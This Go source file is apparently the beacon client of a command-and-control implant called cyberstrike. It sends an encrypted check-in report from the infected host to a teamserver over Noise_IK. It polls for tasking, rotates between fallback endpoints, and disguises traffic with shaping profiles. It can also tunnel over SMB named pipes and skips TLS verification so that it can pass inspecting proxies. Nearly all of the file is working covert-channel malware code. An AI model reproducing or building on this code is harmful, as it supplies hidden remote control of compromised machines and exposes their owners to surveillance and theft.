package main

import (
	"bytes"
	"context"
	"crypto/ed25519"
	"crypto/tls"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"sort"
	"strings"
	"time"

	"github.com/flynn/noise"
	"google.golang.org/protobuf/proto"

	pb "github.com/cyberstrike/cyberstrike/gen/go/cyberstrike/v1"
	"github.com/cyberstrike/cyberstrike/internal/hbpolicy"
	"github.com/cyberstrike/cyberstrike/internal/noisechan"
	"github.com/cyberstrike/cyberstrike/internal/provision"
	"github.com/cyberstrike/cyberstrike/internal/serverkey"
	"github.com/cyberstrike/cyberstrike/internal/shaping"
	"github.com/cyberstrike/cyberstrike/internal/wire"
)

var (
	errTransportLost    = errors.New("implant: transport lost")
	errKeyEpochConflict = errors.New("implant: transport key epoch conflict")
)

type endpointState struct {
	URL       string
	Transport string
	Priority  uint32
}

type implantClient struct {
	cfg        provision.ImplantConfig
	http       *http.Client
	static     noise.DHKey
	peerStatic []byte

	endpoints      []endpointState
	endpointIdx    int
	edgeKey        []byte
	profile        *shaping.Profile
	profileVersion uint32

	send        *noise.CipherState
	recv        *noise.CipherState
	sessionID   string
	transportID string
	sendSeq     uint64
	lastRecvSeq uint64
	// epoch is the key epoch of the current transport (from the handshake
	// response). rekeyTo is the epoch a pending rekey handshake should ask for.
	epoch           uint32
	rekeyTo         uint32
	handshakeAt     time.Time
	bytesSinceRekey uint64
	sleepSec        uint32
	jitterPct       uint32
	workWindow      string
	window          *hbpolicy.Window
	// serverKeyEpoch is the Teamserver static Noise key epoch currently used
	// by peerStatic. coldRootPubKey verifies ServerKeyUpdate control frames;
	// rejectedServerKeyEpoch suppresses duplicate warnings for a bad epoch.
	serverKeyEpoch          uint32
	coldRootPubKey          ed25519.PublicKey
	rejectedServerKeyEpoch  uint32
}

func newImplantClient(cfg provision.ImplantConfig) (*implantClient, error) {
	static, err := cfg.StaticKey()
	if err != nil {
		return nil, err
	}
	peer, err := cfg.PeerStatic()
	if err != nil {
		return nil, err
	}
	coldRoot, err := cfg.ColdRootKey()
	if err != nil {
		return nil, err
	}
	if static.Public == nil || len(static.Public) != 32 {
		return nil, errors.New("implant: derived static public key is invalid")
	}
	c := &implantClient{
		cfg: cfg,
		http: &http.Client{
			Timeout: 20 * time.Second,
			Transport: &http.Transport{
				Proxy: http.ProxyFromEnvironment,
				// Outer TLS is only the disposable carrier; the real
				// authentication boundary is L2 Noise_IK. Do not pin the
				// outer certificate so SSL-inspection proxies remain usable.
				TLSClientConfig:   &tls.Config{InsecureSkipVerify: true},
				ForceAttemptHTTP2: true,
			},
		},
		static: static, peerStatic: peer,
		sleepSec: cfg.SleepSec, jitterPct: cfg.JitterPct,
		serverKeyEpoch: cfg.PeerStaticEpoch(), coldRootPubKey: coldRoot,
	}
	pipeName := ""
	if len(cfg.Endpoints) > 0 {
		for _, ep := range cfg.Endpoints {
			c.endpoints = append(c.endpoints, endpointState{URL: strings.TrimRight(ep.URL, "/"), Transport: ep.Transport, Priority: ep.Priority})
		}
	} else {
		transport := "http"
		if cfg.Edge != nil {
			transport = "edge"
		}
		lowerURL := strings.ToLower(strings.TrimSpace(cfg.ServerURL))
		switch {
		case strings.HasPrefix(lowerURL, "pipe://"):
			pipeName = strings.TrimSpace(cfg.ServerURL[len("pipe://"):])
			transport = "smb"
		case strings.HasPrefix(lowerURL, `\\.\pipe\`):
			pipeName = strings.TrimSpace(cfg.ServerURL)
			transport = "smb"
		}
		urlStr := strings.TrimRight(cfg.ServerURL, "/")
		if pipeName != "" {
			urlStr = "http://pipe.local"
		}
		c.endpoints = []endpointState{{URL: urlStr, Transport: transport}}
	}
	if pipeName != "" {
		name := pipeName
		c.http = &http.Client{
			Timeout: 20 * time.Second,
			Transport: &http.Transport{
				DialContext: func(ctx context.Context, network, addr string) (net.Conn, error) {
					return dialNamedPipe(name)
				},
			},
		}
	}
	sort.SliceStable(c.endpoints, func(i, j int) bool { return c.endpoints[i].Priority < c.endpoints[j].Priority })
	if cfg.Edge != nil {
		key, err := cfg.EdgeGateKey()
		if err != nil {
			return nil, err
		}
		c.edgeKey = key
		if len(cfg.Edge.Profiles) == 0 {
			return nil, errors.New("implant: edge config has no profiles")
		}
		p := cfg.Edge.Profiles[0]
		if err := p.Spec.Normalize(); err != nil {
			return nil, fmt.Errorf("implant: edge profile: %w", err)
		}
		c.profile = &p.Spec
		c.profileVersion = p.Version
	}
	return c, nil
}

func (c *implantClient) currentEndpoint() endpointState {
	if len(c.endpoints) == 0 {
		return endpointState{URL: strings.TrimRight(c.cfg.ServerURL, "/"), Transport: "http"}
	}
	if c.endpointIdx < 0 || c.endpointIdx >= len(c.endpoints) {
		c.endpointIdx = 0
	}
	return c.endpoints[c.endpointIdx]
}

func (c *implantClient) rotateEndpoint() {
	if len(c.endpoints) > 1 {
		c.endpointIdx = (c.endpointIdx + 1) % len(c.endpoints)
	}
}

// SetEndpoints applies a ControlMessage.UpdateEndpoints migration order.
func (c *implantClient) SetEndpoints(candidates []*pb.EndpointCandidate) {
	now := time.Now().UTC()
	var next []endpointState
	for _, ep := range candidates {
		uri := strings.TrimRight(strings.TrimSpace(ep.GetUri()), "/")
		if uri == "" {
			continue
		}
		if ts := ep.GetNotBefore(); ts != nil && now.Before(ts.AsTime()) {
			continue
		}
		if ts := ep.GetExpiresAt(); ts != nil && !ts.AsTime().IsZero() && now.After(ts.AsTime()) {
			continue
		}
		transport := ep.GetTransport()
		if transport == "" {
			if c.profile != nil {
				transport = "edge"
			} else {
				transport = "http"
			}
		}
		next = append(next, endpointState{URL: uri, Transport: transport, Priority: ep.GetPriority()})
	}
	if len(next) == 0 {
		return
	}
	sort.SliceStable(next, func(i, j int) bool { return next[i].Priority < next[j].Priority })
	c.endpoints = next
	c.endpointIdx = 0
}

func (c *implantClient) resetTransport() {
	c.send, c.recv = nil, nil
	c.sessionID, c.transportID = "", ""
	c.sendSeq, c.lastRecvSeq = 0, 0
	// Drop the epoch so the next handshake adopts whatever epoch the server
	// persisted (it may have advanced while our response was lost). The
	// applied sleep/jitter/work window stay in effect until the new transport
	// re-delivers the heartbeat policy.
	c.epoch, c.rekeyTo = 0, 0
	c.bytesSinceRekey = 0
}

func (c *implantClient) postRaw(ctx context.Context, method, urlStr, host string, header map[string]string, body []byte) ([]byte, int, error) {
	req, err := http.NewRequestWithContext(ctx, method, urlStr, bytes.NewReader(body))
	if err != nil {
		return nil, 0, err
	}
	if host != "" {
		req.Host = host
	}
	for k, v := range header {
		req.Header.Set(k, v)
	}
	resp, err := c.http.Do(req)
	if err != nil {
		return nil, 0, err
	}
	defer resp.Body.Close()
	data, err := io.ReadAll(io.LimitReader(resp.Body, 8<<20))
	if err != nil {
		return nil, resp.StatusCode, err
	}
	return data, resp.StatusCode, nil
}

func (c *implantClient) post(ctx context.Context, path string, body []byte, header map[string]string) ([]byte, int, error) {
	ep := c.currentEndpoint()
	edgeMode := c.profile != nil && (ep.Transport == "" || ep.Transport == "edge")
	if edgeMode {
		shaped, err := shaping.EncodeRequest(*c.profile, c.edgeKey, c.cfg.ListenerID, c.profileVersion, body, time.Now().UTC())
		if err != nil {
			return nil, 0, err
		}
		for k, v := range header {
			shaped.Header[k] = v
		}
		urlStr := ep.URL + shaped.Path
		if shaped.Query != "" {
			urlStr += "?" + shaped.Query
		}
		data, status, err := c.postRaw(ctx, shaped.Method, urlStr, shaped.Host, shaped.Header, shaped.Body)
		if err != nil {
			c.rotateEndpoint()
			return nil, 0, fmt.Errorf("implant: edge post: %w", err)
		}
		if status < 200 || status >= 300 {
			c.rotateEndpoint()
			return nil, status, fmt.Errorf("implant: edge response status %d", status)
		}
		decoded, err := shaping.DecodeResponsePayload(*c.profile, data)
		if err != nil {
			c.rotateEndpoint()
			return nil, status, fmt.Errorf("implant: invalid shaped response: %w", err)
		}
		return decoded, status, nil
	}
	urlStr := ep.URL + path
	data, status, err := c.postRaw(ctx, http.MethodPost, urlStr, "", header, body)
	if err != nil {
		c.rotateEndpoint()
		return nil, 0, err
	}
	return data, status, nil
}

// handshake performs a Noise_IK handshake and establishes a transport.
// requestedEpoch is 0 for a fresh/adopting handshake, the current epoch for a
// reconnect, or current+1 to ratchet the key epoch.
func (c *implantClient) handshake(ctx context.Context, requestedEpoch uint32) error {
	report := collectCheckin(c.cfg)
	reportBytes, err := proto.Marshal(report)
	if err != nil {
		return fmt.Errorf("implant: marshal checkin: %w", err)
	}
	hs, err := noisechan.NewInitiator(c.static, c.peerStatic)
	if err != nil {
		return err
	}
	msg1, _, _, err := hs.WriteMessage(nil, reportBytes)
	if err != nil {
		return fmt.Errorf("implant: write handshake: %w", err)
	}
	reqBytes, err := proto.Marshal(&pb.HandshakeMessage{NoiseMessage: msg1, KeyEpoch: requestedEpoch})
	if err != nil {
		return err
	}
	data, status, err := c.post(ctx, "/v1/handshake", reqBytes, nil)
	if err != nil {
		return fmt.Errorf("implant: handshake post: %w", err)
	}
	if status == http.StatusConflict {
		return errKeyEpochConflict
	}
	if status != http.StatusOK {
		return fmt.Errorf("implant: handshake rejected: status %d: %s", status, snippet(data))
	}
	var hsResp pb.HandshakeMessage
	if err := proto.Unmarshal(data, &hsResp); err != nil {
		return fmt.Errorf("implant: unmarshal handshake response: %w", err)
	}
	ackBytes, sendCS, recvCS, err := hs.ReadMessage(nil, hsResp.GetNoiseMessage())
	if err != nil || sendCS == nil || recvCS == nil {
		return fmt.Errorf("implant: finish handshake: %w", err)
	}
	var ack pb.CheckinAck
	if err := proto.Unmarshal(ackBytes, &ack); err != nil {
		return fmt.Errorf("implant: unmarshal ack: %w", err)
	}
	if ack.GetSessionId() == "" || ack.GetTransportId() == "" {
		return errors.New("implant: checkin ack missing session or transport id")
	}
	c.send, c.recv = sendCS, recvCS
	c.sessionID, c.transportID = ack.GetSessionId(), ack.GetTransportId()
	c.sendSeq, c.lastRecvSeq = 0, 0
	c.epoch = hsResp.GetKeyEpoch()
	if c.epoch == 0 {
		c.epoch = 1
	}
	if e := hsResp.GetServerKeyEpoch(); e > 0 {
		c.serverKeyEpoch = e
		c.rejectedServerKeyEpoch = 0
	}
	c.rekeyTo = 0
	c.handshakeAt = time.Now()
	c.bytesSinceRekey = 0
	if ack.GetSleepSec() > 0 {
		c.sleepSec = ack.GetSleepSec()
	}
	if ack.GetJitterPct() > 0 {
		c.jitterPct = ack.GetJitterPct()
	}
	return nil
}

func (c *implantClient) poll(ctx context.Context, bundle *pb.FrameBundle) (*pb.FrameBundle, error) {
	if c.send == nil || c.recv == nil || c.transportID == "" {
		return nil, errTransportLost
	}
	plain, err := wire.EncodeFrameBundle(bundle)
	if err != nil {
		return nil, err
	}
	c.sendSeq++
	ct, err := noisechan.Seal(c.send, c.sendSeq, plain)
	if err != nil {
		return nil, err
	}
	reqBytes, err := proto.Marshal(&pb.SealedEnvelope{KeyEpoch: c.epoch, Sequence: c.sendSeq, Ciphertext: ct})
	if err != nil {
		return nil, err
	}
	data, status, err := c.post(ctx, "/v1/poll", reqBytes, map[string]string{"X-CS-Transport": c.transportID})
	if err != nil {
		return nil, fmt.Errorf("implant: poll post: %w", err)
	}
	c.bytesSinceRekey += uint64(len(reqBytes)) + uint64(len(data))
	if status == http.StatusUnauthorized || status == http.StatusNotFound || status == http.StatusConflict {
		return nil, errTransportLost
	}
	if status != http.StatusOK {
		return nil, fmt.Errorf("implant: poll rejected: status %d: %s", status, snippet(data))
	}
	var env pb.SealedEnvelope
	if err := proto.Unmarshal(data, &env); err != nil {
		return nil, fmt.Errorf("implant: unmarshal poll envelope: %w", err)
	}
	if env.GetSequence() <= c.lastRecvSeq {
		return nil, errors.New("implant: replayed poll response")
	}
	respPlain, err := noisechan.Open(c.recv, env.GetSequence(), env.GetCiphertext())
	if err != nil {
		return nil, err
	}
	c.lastRecvSeq = env.GetSequence()
	resp, err := wire.DecodeFrameBundle(respPlain)
	if err != nil {
		return nil, err
	}
	return resp, nil
}

func snippet(b []byte) string {
	if len(b) > 200 {
		b = b[:200]
	}
	return strings.TrimSpace(string(b))
}

// applyServerKeyUpdate verifies a cold-root signed ServerKeyUpdate and adopts
// the new server static key for subsequent handshakes. Adoption sets rekeyTo
// so the current transport is replaced with one negotiated under the new key
// (the old transport remains usable for polling until then). Duplicate or
// older epochs are ignored; a rejected epoch is remembered so the server's
// idempotent re-delivery does not spam warnings.
func (c *implantClient) applyServerKeyUpdate(upd *pb.ServerKeyUpdate) (bool, error) {
	if upd == nil {
		return false, nil
	}
	epoch := upd.GetEpoch()
	if epoch == 0 || epoch <= c.serverKeyEpoch {
		return false, nil
	}
	if epoch == c.rejectedServerKeyEpoch {
		return false, nil
	}
	if len(c.coldRootPubKey) != ed25519.PublicKeySize {
		c.rejectedServerKeyEpoch = epoch
		return false, errors.New("implant: no cold-root verify key configured; ignoring server key update")
	}
	publicKey := upd.GetPublicKey()
	if len(publicKey) != 32 || !serverkey.VerifyRotation(c.coldRootPubKey, epoch, publicKey, upd.GetSignature()) {
		c.rejectedServerKeyEpoch = epoch
		return false, errors.New("implant: invalid server key update signature")
	}
	c.peerStatic = append([]byte(nil), publicKey...)
	c.serverKeyEpoch = epoch
	c.rejectedServerKeyEpoch = 0
	if c.epoch > 0 && c.rekeyTo <= c.epoch {
		c.rekeyTo = c.epoch + 1
	}
	return true, nil
}
